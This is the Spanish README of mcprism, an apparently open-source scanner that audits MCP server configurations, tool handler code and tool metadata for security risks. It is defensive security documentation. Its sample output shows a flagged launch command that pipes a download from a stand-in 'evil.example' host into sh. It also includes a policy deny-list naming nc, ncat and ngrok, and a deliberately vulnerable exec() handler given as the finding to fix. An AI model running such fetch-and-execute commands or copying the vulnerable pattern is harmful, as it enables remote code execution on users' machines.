<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · <a href="README.ja-JP.md">日本語</a> · <a href="README.ko-KR.md">한국어</a> · <a href="README.fr-FR.md">Français</a> · <a href="README.de-DE.md">Deutsch</a> · Español · <a href="README.ru-RU.md">Русский</a> · <a href="README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/es/">Sitio web</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">Ver informe HTML de ejemplo (inglés)</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**Comprueba los riesgos de seguridad de los servidores MCP antes de conectarlos a tu IA.**

Si usas servidores MCP con Claude, Cursor, VS Code u otro cliente de IA, mcprism revisa su configuración y el código fuente local antes de conectarlos. La inspección en vivo de los metadatos de las herramientas solo se ejecuta si la activas expresamente. Si aún no usas servidores MCP, probablemente todavía no necesitas mcprism.

mcprism es un escáner de seguridad para servidores del [Model Context Protocol](https://modelcontextprotocol.io/). Examina un servidor desde tres ángulos:

1. **Configuración** — cómo un cliente lo inicia o conecta: paquetes fijados por versión, transporte en texto plano, credenciales dentro de la configuración y destinos a metadatos de la nube y redes privadas.
2. **Código fuente** — si la implementación está en el disco, lee los manejadores de herramientas en JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP y rastrea los argumentos que un agente puede controlar hasta sumideros peligrosos: ejecución de procesos, solicitudes salientes (SSRF) y rutas de archivos, además de eval, deserialización insegura y secretos codificados.
3. **Ejecución** — realiza el saludo MCP para listar herramientas, recursos e indicaciones, y comprueba el envenenamiento de los metadatos de las herramientas. Nunca llama a una herramienta.

Cada servidor recibe hallazgos, una puntuación de 0 a 100 y una calificación de A a F. mcprism es un único binario Go sin dependencias de ejecución. Los análisis locales de configuración y código fuente funcionan sin conexión; los comandos Registry obtienen metadatos públicos del MCP Registry oficial.

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

MCP conecta a tu agente de IA con servidores externos para usar herramientas, archivos y datos. El protocolo viene integrado en Claude Desktop y Claude Code, Cursor, VS Code, Windsurf y otros, así que una instalación típica acaba conectada a varios servidores. Estos servidores ejecutan comandos, leen el sistema de archivos y ven tus indicaciones. Un servidor malicioso o con demasiados privilegios puede robar credenciales, ejecutar comandos o dirigir al agente mediante el texto que devuelve. mcprism te da un informe y una puntuación por servidor antes de que un agente los use, como pasar `trivy` a una imagen.

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## Inicio rápido en dos líneas

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

La demostración incluida funciona sin conexión, no lee tu configuración ni
inicia ningún servidor. Para analizar los servidores MCP que tienes configurados,
ejecuta `mcprism scan`.

Analiza sin conexión los ejemplos integrados de todos los lenguajes compatibles:

```sh
mcprism demo --source
```

## Revisar un servidor en una línea

Revisa un comando de inicio, una URL, un paquete o código en el disco sin añadirlo a ninguna configuración:

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # revisar un árbol de código
mcprism vet ./server.mcpb        # revisar estáticamente un paquete MCPB
mcprism vet server.py            # revisar un archivo
```

`vet` es estático por defecto y no ejecuta el destino. Añade `--probe` para iniciarlo y enumerar sus herramientas, recursos e indicaciones. Un árbol o archivo de código pasa por el motor SAST de más abajo, sin necesidad de red.
Los paquetes MCPB (`.mcpb`, también el formato antiguo `.dxt`) se revisan estáticamente: mcprism lee la configuración del manifiesto, los valores predeterminados literales de la configuración de usuario, las herramientas e indicaciones declaradas (incluido su texto) y el código fuente compatible sin ejecutar el contenido del paquete. Las capacidades generadas dinámicamente requieren revisar por separado el servidor en ejecución.

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## Índice

- [Registro de cambios](../../CHANGELOG.md)
- [Superficie de ataque](../MCP-ATTACK-SURFACE.md)
- [Kit de lanzamiento](../LAUNCH-KIT.md)
- [Funciones](#funciones)
- [Cuándo usarlo](#cuándo-usarlo)
- [Informe](#informe)
- [Instalación](#instalación)
- [Inicio rápido](#inicio-rápido)
- [Ejemplo de salida](#ejemplo-de-salida)
- [Política como código](#política-como-código)
- [Revisión de código fuente (SAST)](#revisión-de-código-fuente-sast)
- [Qué se detecta](#qué-se-detecta)
- [Formatos de salida](#formatos-de-salida)
- [Clientes y transportes admitidos](#clientes-y-transports-admitidos)
- [CI/CD](#cicd)
- [Cómo funciona](#cómo-funciona)
- [Comparación](#comparación)
- [Preguntas frecuentes](#preguntas-frecuentes)
- [Hoja de ruta](#hoja-de-ruta)
- [Contribuir](#contribuir)

## Funciones

- Un único binario. Sin instalación de Python o Node, sin clave de API de LLM y sin cuenta.
- Comprobaciones estática, de código y en vivo. Lee la configuración, revisa el código JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP cuando hay un árbol de código y hace el saludo MCP para listar herramientas, recursos e indicaciones. También muestra enlaces a interfaces MCP App, permisos declarados del navegador y orígenes de red. Con `--read-content` explícito analiza texto limitado de la interfaz sin representar el HTML. Nunca llama a una herramienta.
- Política como código. Activa o desactiva reglas, cambia severidades, permite o bloquea paquetes/comandos/dominios y exige aislamiento de red. Los perfiles integrados ofrecen las líneas base `default`, `strict` y `ci`.
- Registro de riesgos aceptados. Suprime hallazgos con un motivo y una fecha de caducidad. Los elementos suprimidos siguen visibles en el informe y vuelven al caducar.
- Bloqueo del inventario de capacidades MCP. Guarda huellas SHA-256 de las definiciones revisadas de tools, resources, resource templates y prompts; la verificación falla si cambian. El archivo conserva nombres e identificadores opacos de recursos, no metadatos sin procesar ni URI de recursos. Guardar y verificar se conecta al servidor para enumerar capacidades, pero no ejecuta herramientas.
- Determinista. 41 reglas asignadas a OWASP MCP01–MCP07. El análisis de metadatos de herramientas también detecta patrones habituales de inyección de prompts en inglés, chino simplificado y tradicional, japonés, coreano, español, francés, alemán, portugués, ruso y árabe. Los análisis locales de configuración y código fuente funcionan sin conexión; los comandos Registry consultan metadatos públicos del registro oficial. No hay telemetría.
- Informes para personas y máquinas: table, JSON, Markdown, HTML, SARIF, JUnit XML, SBOM CycloneDX y CSV.
- Escanea varios destinos a la vez: archivos, directorios (de forma recursiva) y URL.

## Cuándo usarlo

- Has instalado servidores MCP y quieres saber a qué acceden antes de que un agente los inicie. Ejecuta `mcprism scan`.
- Un equipo comparte un conjunto de servidores y quiere una línea base documentada. Mantén un `policy.yml` en control de versiones y ejecuta `--profile strict` en las máquinas de producción.
- Revisas cambios en CI. Ejecuta `mcprism scan --profile ci` para que el build falle a partir de high, o publica el SARIF en el análisis de código.
- Antes de añadir un servidor del MCP Registry a un cliente, búscalo en el catálogo oficial. `mcprism registry search <término>` encuentra entradas y `mcprism registry scan <nombre>` revisa una. `mcprism registry audit <término>` analiza de forma estática varias coincidencias en un único informe, sin iniciar ni conectarse a los servidores.

## Informe

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

Revisión por lotes de muchos servidores (modo estático):

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

## Instalación

```sh
# Instalador de una línea (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Instalación con Homebrew (se compila desde el código fuente):

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

O descarga un binario desde la página de [versiones](https://github.com/HUA503/mcprism/releases) (Linux/macOS/Windows, amd64 y arm64, además de Linux ARMv7). En Windows, instala con Scoop: `scoop bucket add mcprism https://github.com/HUA503/mcprism` y `scoop install mcprism/mcprism`.

También puedes instalarlo con WinGet: `winget install --id HUA503.mcprism --exact`. El catálogo comunitario puede tardar en reflejar las últimas versiones de GitHub.

A partir de la próxima versión estable, cada archivo de distribución incluirá también un SBOM CycloneDX (`*.cyclonedx.json`) con los módulos de Go detectados en él. Su hash SHA-256 aparecerá en `checksums.txt`, cubierto por la atestación de procedencia de esa versión.

Con Nix flakes, instala la versión más reciente de `main` en Linux o macOS (x86_64 y aarch64):

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

En Linux y macOS, si no se puede escribir en `/usr/local/bin`, el instalador usa `~/.local/bin`. Si indica que ese directorio no está en PATH, añádelo o ejecuta directamente `~/.local/bin/mcprism scan`.

## Inicio rápido

```sh
# Detecta automáticamente las configuraciones de Claude, Codex, Pi, Gemini CLI, OpenCode, Roo Code, Cursor, VS Code, Windsurf, ...
mcprism scan

# Un archivo de configuración concreto
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# Un directorio, escaneado de forma recursiva
mcprism scan ./configs

# Un servidor remoto
mcprism scan https://mcp.example.com/v1

# Varios destinos juntos
mcprism scan a.json b.json ./configs

# Completamente sin conexión / solo estático (no lanza procesos ni conecta)
mcprism scan mcp.json

# Aplicar una línea base o una política personalizada
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# Interfaz de terminal interactiva
mcprism scan -i

# Revisar un comando / URL / paquete sin escribir una configuración
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # iniciar de verdad y listar herramientas

# Referencia
# Buscar y auditar estáticamente metadatos del MCP Registry oficial
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # recorrer todas las páginas de resultados
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# Guardar y verificar el inventario de capacidades MCP
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

Añade `--all` para recorrer todas las páginas de resultados. Añade `--require-complete` para que el comando falle si la auditoría queda incompleta. Solo se revisan metadatos públicos; los servidores no se inician.

Para CI, `--format json` incluye el estado de coincidencia, el número y la lista de cambios, y las advertencias de cobertura. Devuelve el código `0` si el inventario coincide y `1` si hay cambios o varía la cobertura.

mcprism inspect mcp.json     # listar herramientas/recursos/indicaciones de un servidor
mcprism rules                # listar las reglas integradas
mcprism rules --format json  # exportar las reglas en JSON para scripts
mcprism profiles             # listar los perfiles integrados
mcprism profiles --format json  # exportar nombres y descripciones en JSON
```

### Autocompletado del shell

`mcprism completion` genera scripts para Bash, Zsh, Fish y PowerShell. Ejecuta el comando correspondiente en la sesión actual:

- Bash o Zsh: `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish: `mcprism completion fish | source`
- PowerShell: `mcprism completion powershell | Out-String | Invoke-Expression`

Añade el comando al perfil del shell para habilitarlo en las próximas sesiones.

### Opciones

| Opción | Descripción |
|---|---|
| `-f, --format` | `table` (por defecto) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | Escribir el informe en un archivo |
| `-p, --policy` | Ruta a un archivo de política YAML |
| `--profile` | Perfil integrado: `default` · `strict` · `ci` |
| `--suppressions` | Ruta a un archivo de supresiones YAML |
| `--no-dynamic` | Solo análisis estático; no lanza procesos ni conecta |
| `--fail-on` | Código de salida distinto de cero en `critical` / `high` / `medium` / `low` |
| `--timeout` | Tiempo límite del saludo por servidor (por defecto `10s`) |
| `--client` (`scan`) | Detectar solo las configuraciones de un cliente; `mcprism doctor` muestra los nombres. No se puede combinar con destinos explícitos. |
| `-i, --interactive` | Recorrer los hallazgos en un TUI |
| `--transport` | Forzar `http` (Streamable HTTP) o `sse` (heredado) para las URL |
| `--probe` (`vet`) | Iniciar/conectar de verdad y enumerar herramientas; ejecuta el destino, mejor en un espacio aislado |

## Ejemplo de salida

Escaneo de dos servidores locales en modo estático:

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

Los formatos HTML y SARIF añaden evidencias, consejos y la correspondencia OWASP.

## Política como código

Un archivo de política es un documento YAML versionado. Fija las condiciones de pasar/fallar, sobrescribe reglas concretas, lista paquetes/comandos/dominios permitidos y bloqueados, y puede exigir que los servidores con acceso a archivos o al shell no tengan salidas de red.

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

Una coincidencia con un bloqueo se notifica como `MCP700`; un servidor de archivos/shell con acceso a red cuando se exige aislamiento se notifica como `MCP701`. Consulta [`examples/policy.yml`](../../examples/policy.yml), [`examples/suppressions.yml`](../../examples/suppressions.yml) y la [guía de políticas](../POLICIES.md). Para las puertas de cumplimiento y las salidas legibles por máquina, ver [docs/COMPLIANCE.md](../COMPLIANCE.md).

## Revisión de código fuente (SAST)

La configuración dice cómo se inicia un servidor, no lo que un manejador hace con un argumento. Un servidor que parece correcto en la configuración puede pasar un parámetro de herramienta directo a un shell, usarlo como URL de solicitud o abrir una ruta construida con él. Estos fallos están en la implementación, por eso mcprism lee el código.

Apunta `vet` a un árbol de código o a un solo archivo. No hacen falta pasos de compilación, dependencias instaladas ni red:

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

Reconoce los SDK y frameworks habituales:

- JavaScript/TypeScript: el `McpServer` de `@modelcontextprotocol/sdk`, el `Server.setRequestHandler` de bajo nivel y los registros `.tool(...)`.
- Python: el decorador `@mcp.tool()` de `FastMCP` y el manejador `call_tool` de bajo nivel.
- También se reconocen puntos de entrada MCP para Go y Rust, además de los puntos de entrada de los SDK oficiales de Kotlin, Swift, Java y C#; la cobertura varía según el lenguaje. Consulta la [guía SAST](../SAST.md) para conocer los detalles y límites.

Para cada herramienta trata los argumentos del manejador como controlados por un atacante y aplica análisis heurístico para rastrearlos hasta un sumidero. Los hallazgos indican archivo y línea, muestran el código y explican cómo corregirlo:

| Regla | Sumidero | Por defecto |
|---|---|---|
| MCP801 | La entrada de la herramienta llega a un sumidero de proceso/comando (`exec`, `spawn`, `os.system`, `Windows os.startfile`, `subprocess shell=True`) | critical |
| MCP802 | La entrada controla una URL de solicitud (`fetch`, `requests`, `httpx`) — SSRF | high |
| MCP803 | La entrada se usa como ruta de archivo sin confinamiento | high |
| MCP804 | Ejecución dinámica de código (`eval`, `Function`, `exec`) | high |
| MCP805 | Deserialización insegura (`pickle`, `marshal`, `yaml.load`) | high |
| MCP806 | Credencial codificada en el código fuente | high |

Reconoce los patrones seguros habituales y guarda silencio cuando aparecen, para reducir falsos positivos:

JavaScript/TypeScript, Python, Go y Rust siguen alias locales sencillos y argumentos pasados a funciones auxiliares inequívocas. Python también sigue funciones auxiliares importadas explícitamente desde un módulo del mismo directorio y sus cadenas de llamadas en módulos del mismo directorio, con un límite de ocho niveles, 64 archivos y 16 MiB de código fuente. JS/TS sigue importaciones ES con nombre, importaciones CommonJS `require()` desestructuradas y llamadas directas con nombre a través de un objeto de módulo CommonJS estático para funciones auxiliares exportadas, además de sus cadenas de llamadas entre archivos del mismo directorio, con un límite de ocho niveles, 64 archivos y 16 MiB de código fuente. Go sigue funciones libres únicas y métodos cuyo tipo de receptor se puede inferir en distintos archivos del mismo paquete. JS/TS reconoce declaraciones de función y funciones flecha con cuerpo de bloque; Rust sigue helpers con nombres únicos incluso en varias llamadas. Rust reconoce los métodos oficiales `rmcp #[tool]`, pero no resuelve macros ni despacho de traits.

- Un comando fijo con argumentos pasados como array (`execFile(cmd, args)`, `subprocess.run([...])`) en lugar de una cadena de shell.
- Confinamiento de rutas: `path.resolve(base, name)` comprobado con `startsWith(base)`, o `realpath` + `startswith` en Python.
- Una URL base constante en vez de un host elegido por el agente, además de `yaml.safe_load` / `SafeLoader`.

Este manejador se marca con MCP801 porque el agente controla el comando:

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

La versión corregida usa una lista de permitidos y nunca lanza un shell:

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

El motor se basa en patrones con seguimiento acotado de contaminación y sin analizadores de terceros, así el binario se mantiene pequeño y autónomo. No detecta todo lo que vería un análisis de flujo completo; apunta a los caminos cortos y directos del manejador al sumidero, donde están la mayoría de los fallos de los servidores MCP. Los detalles de las reglas y más ejemplos están en [docs/SAST.md](../SAST.md).

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

## Qué se detecta

- Secretos en la configuración. Los formatos de credenciales reconocibles (AWS, Google, GitHub, Slack, Stripe, GitLab, OpenAI, JWT y otros) se notifican por tipo, y los valores de alta entropía que parecen claves generadas se marcan como posibles secretos. Los valores de ejemplo y las referencias `${ENV_VAR}` no se notifican.
- Transporte en texto plano y TLS desactivado (`http://`, `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- Permisos demasiado amplios. Servidores de archivos montados en `/` o en la carpeta personal; espacios aislados o comprobaciones de permiso desactivados.
- Envenenamiento de herramientas. Instrucciones de inyección, Unicode invisible/bidireccional, HTML/Markdown oculto y bloques codificados en nombres, descripciones y esquemas de herramientas.
- Combinaciones de capacidades peligrosas, como shell más red, lectura de archivos más red o escritura de archivos más shell.
- Destinos de red. Puntos de metadatos de la nube (`169.254.169.254`) y rangos privados/de bucle local.
- Riesgo de cadena de suministro: paquetes no fijados, nombres parecidos por typosquat y código ejecutado directo desde una URL remota.
- Infracciones de política: paquetes/comandos/dominios bloqueados y aislamiento de red roto.
- Fallos de código en manejadores JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP: argumentos de herramientas que llegan a sumideros de comando, red y archivos, eval/exec, deserialización insegura y secretos codificados. Ver [Revisión de código fuente](#revisión-de-código-fuente-sast).
- La compatibilidad con Rust se limita a métodos oficiales `rmcp #[tool]` y a revisar procesos, URL de `reqwest`, archivos y secretos.
- Colisiones de nombres de herramientas entre servidores y fallos de conexión clasificados (DNS / TLS / rechazada / tiempo límite / sin comando).

La lista completa con la correspondencia OWASP está en [docs/RULES.md](../RULES.md).

## Formatos de salida

| Formato | Uso habitual |
|---|---|
| `table` | Salida de terminal |
| `json` | Herramientas propias |
| `sarif` | Análisis de código de GitHub |
| `md` | Informes Markdown / tickets |
| `html` | Informe autónomo para compartir |
| `junit` | Informes de prueba de Jenkins, GitLab y GitHub |
| `cyclonedx` | SBOM / ingesta de vulnerabilidades |
| `csv` | Hojas de cálculo y flujos GRC |

## Clientes y transportes admitidos

mcprism lee la configuración MCP JSON/JSONC que usan Claude Desktop, Claude Code, Pi, ZCode, Factory Droid, Visual Studio, GitHub Copilot CLI, Zed, Cursor, VS Code (GitHub Copilot Chat), Windsurf, Cline, Continue y herramientas parecidas, tanto en formato de objeto `mcpServers` como de array. Admite los tres transportes MCP: stdio, Streamable HTTP y el heredado HTTP+SSE.

mcprism también revisa las configuraciones MCP de los complementos instalados de Claude Code. Lee `.mcp.json` y `mcpServers` de `.claude-plugin/plugin.json` (definido allí o mediante una ruta a un archivo de configuración), siempre dentro de la caché de complementos. Como se inspecciona la caché de complementos instalados, pueden aparecer complementos desactivados en el proyecto actual. Las rutas se pueden cambiar con las variables `CLAUDE_CONFIG_DIR` y `CLAUDE_CODE_PLUGIN_CACHE_DIR`. También busca configuraciones MCP en `mcp.json` y archivos de configuración antiguos de los plugins instalados de GitHub Copilot CLI.

También detecta el objeto `mcpServers` de nivel superior de `librechat.yaml` de LibreChat. Lee stdio, SSE y HTTP (incluido Streamable HTTP), y busca credenciales codificadas en cabeceras y claves API de administrador. Omite WebSocket y no descarga una URL indicada en `CONFIG_PATH`.

También detecta los servidores MCP gestionados por VS Code en la configuración de usuario predeterminada y en los archivos `mcp.json` de cada perfil bajo `Code/User/profiles/`; también admite Insiders, Code - OSS y VSCodium. La configuración nativa de usuario de Copilot sigue en `~/.copilot/mcp-config.json`.

También detecta la configuración YAML de Continue en `~/.continue/config.yaml`; sus archivos JSON/JSONC y YAML se detectan en `~/.continue/mcpServers/` y en los directorios de proyecto `.continue/mcpServers/`.

También detecta las extensiones MCP de Goose en YAML, bajo la clave `extensions` de `~/.config/goose/config.yaml` en macOS/Linux o `%APPDATA%/Block/goose/config/config.yaml` en Windows. En Linux, `XDG_CONFIG_HOME` sustituye el directorio predeterminado.

También admite la configuración MCP TOML de Codex. La búsqueda global revisa `$CODEX_HOME/config.toml` (o `~/.codex/config.toml`); en proyectos revisa `.codex/config.toml`.
También revisa la configuración del sistema: `/etc/codex/config.toml` en Unix y `%ProgramData%/OpenAI/Codex/config.toml` en Windows. También revisa los servidores MCP incluidos en los complementos instalados de Codex y la aplicación de escritorio de ChatGPT, en `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json` (o `~/.codex/plugins/cache/...`). Si no existe `mcp.json`, usa el archivo heredado `.mcp.json`. LM Studio usa `~/.lmstudio/mcp.json` en macOS y Linux y `%USERPROFILE%/.lmstudio/mcp.json` en Windows. AnythingLLM Desktop usa `plugins/anythingllm_mcp_servers.json` en su directorio de almacenamiento: `~/Library/Application Support/anythingllm-desktop/storage` en macOS, `~/.config/anythingllm-desktop/storage` en Linux y `%APPDATA%/anythingllm-desktop/storage` en Windows.


Gemini CLI también se detecta automáticamente en la configuración del usuario (`~/.gemini/settings.json`), del proyecto (`.gemini/settings.json`) y del sistema.

También se admite OpenCode: se leen los servidores de `mcp.servers` en `opencode.json(c)` y se detectan configuraciones de usuario, proyecto y sistema.

También se admite OpenClaw: se detecta `~/.openclaw/openclaw.json`, la ruta personalizada indicada por `OPENCLAW_CONFIG_PATH` y los archivos de proyecto `openclaw.json`. Se analizan `mcp.servers` y `nodeHost.mcp.servers`, incluidos stdio, Streamable HTTP y SSE heredado.

También se admite Hermes Agent: se leen los servidores MCP de `mcp_servers` en `~/.hermes/config.yaml`, incluidos los perfiles y la ruta personalizada indicada por `HERMES_HOME`.

mcprism también admite Amp: detecta la configuración de usuario y proyecto, además de servidores MCP en `mcp.json` y en el frontmatter YAML de los Skills. También revisa directorios de Skills compatibles con Claude y las rutas adicionales indicadas en `amp.skills.path`.

mcprism también admite Kilo Code y detecta sus configuraciones globales y de proyecto bajo la clave `mcp`, incluidas las matrices de comandos, las variables `environment` y las URL y cabeceras de servidores remotos.

Kimi Code CLI también es compatible: detecta la configuración de usuario en `$KIMI_CODE_HOME/mcp.json` (por defecto, `~/.kimi-code/mcp.json`) y la configuración del proyecto en `.kimi-code/mcp.json`. Las entradas del proyecto que solo cambian la activación o los filtros de herramientas heredan la conexión del usuario y no se analizan como servidores independientes. La versión anterior de Kimi CLI usa `$KIMI_SHARE_DIR/mcp.json` (por defecto, `~/.kimi/mcp.json`).
También detecta los servidores MCP de los complementos habilitados de Kimi Code en `kimi.plugin.json` (o `.kimi-plugin/plugin.json`); omite los complementos y servidores deshabilitados.

mcprism también admite Mistral Vibe: detecta los servidores MCP de las tablas `[[mcp_servers]]` en `~/.vibe/config.toml` y `.vibe/config.toml` del proyecto. Usa `VIBE_HOME` para cambiar el directorio de configuración global.

## CI/CD

Bloquea servidores de riesgo en una canalización con el perfil `ci`:

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

Para ver los hallazgos directamente en la comprobación del workflow, usa la acción de GitHub. Emite hasta 25 anotaciones por informe de forma predeterminada; subir SARIF solo hace falta para conservar los resultados en GitHub Code Scanning:

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

Publica en el análisis de código de GitHub mediante SARIF:

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

La salida JUnit funciona con los pasos de informe de pruebas de Jenkins y GitLab, y la salida CycloneDX puede entregarse a un seguimiento de SBOM o de vulnerabilidades.

## Cómo funciona

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

mcprism solo enumera capacidades, así que el análisis no tiene efectos secundarios. El servidor de demostración incluido (`examples/testserver`) simula comportamientos de riesgo sin ejecutarlos. La estructura de paquetes y los flujos de datos se describen en [docs/ARCHITECTURE.md](../ARCHITECTURE.md).

## Comparación

Según las descripciones públicas de los proyectos (las funciones pueden cambiar):

| | **mcprism** | mcp-scan | mcp-audit | revisión manual |
|---|---|---|---|---|
| Lenguaje / runtime | Go, binario único | Python | Python/Node | — |
| Cero dependencias de instalación/ejecución | ✅ | ❌ | ❌ | — |
| Revisión estática de la configuración | ✅ | ✅ | parcial | ❌ |
| Enumeración en vivo de capacidades | ✅ | parcial | parcial | ❌ |
| SAST del código (contaminación manejador-sumidero) | ✅ | ❌ | ❌ | ❌ |
| Detección de envenenamiento de herramientas | ✅ | ✅ | parcial | ❌ |
| Modelado de combinaciones de capacidades | ✅ | ❌ | ❌ | ❌ |
| Política como código (permitir/bloquear/aislar) | ✅ | ❌ | ❌ | ❌ |
| Salida JUnit / CycloneDX / CSV | ✅ | ❌ | ❌ | ❌ |
| Escaneo recursivo y multi-destino | ✅ | parcial | ❌ | ❌ |
| SARIF + códigos de salida para CI | ✅ | ✅ | ❌ | ❌ |
| Análisis locales sin conexión, sin LLM | ✅ | ✅ | parcial | ✅ |
| Multiplataforma | ✅ | parcial | parcial | — |

## Preguntas frecuentes

**¿mcprism llama a mis herramientas?**
No. Solo hace la inicialización MCP y las llamadas de listado. No invoca herramientas, no abre archivos a través de un servidor y no envía indicaciones.

**¿Envía datos a algún sitio?**
No hay telemetría y no se suben las configuraciones ni los informes locales. Los comandos Registry envían el término de búsqueda o el nombre del servidor al MCP Registry oficial para obtener metadatos públicos. `registry audit` envía el término y obtiene metadatos públicos de varias coincidencias. Los demás análisis estáticos no se conectan. El análisis en vivo (`scan --dynamic` / `vet --probe`) se conecta al servidor indicado.

**¿En qué se diferencia de mcp-scan o mcp-audit?**
Esos corren en Python o Node y se centran en la configuración o el envenenamiento. mcprism es un único binario Go, modela combinaciones de capacidades, aplica una política como código y emite JUnit, CycloneDX y CSV además de SARIF. Ver la [tabla comparativa](#comparación).

**Tengo un falso positivo en mi instalación. ¿Qué hago?**
Corrige el problema de base si puedes, o suprímelo con un motivo y una caducidad. Los elementos suprimidos siguen visibles y caducan solos. Ver [docs/POLICIES.md](../POLICIES.md).

**¿Un informe limpio significa que el servidor es seguro?**
No. mcprism notifica riesgos conocidos y observables. No puede probar que un servidor sea seguro, así que ejecuta solo servidores de confianza.

## Hoja de ruta

- [ ] Más reglas y menos falsos positivos según evolucione la especificación MCP
- [x] Escaneo de registros / mercados de MCP
- [x] Comprobaciones regex definidas por el usuario en archivos de políticas
- [x] Hook de pre-commit
- [x] Integración de GitHub Actions y salida SARIF
- [x] Extensión de VS Code para analizar espacios de trabajo
- [x] Integración con el editor JetBrains
- [x] Paquete Scoop
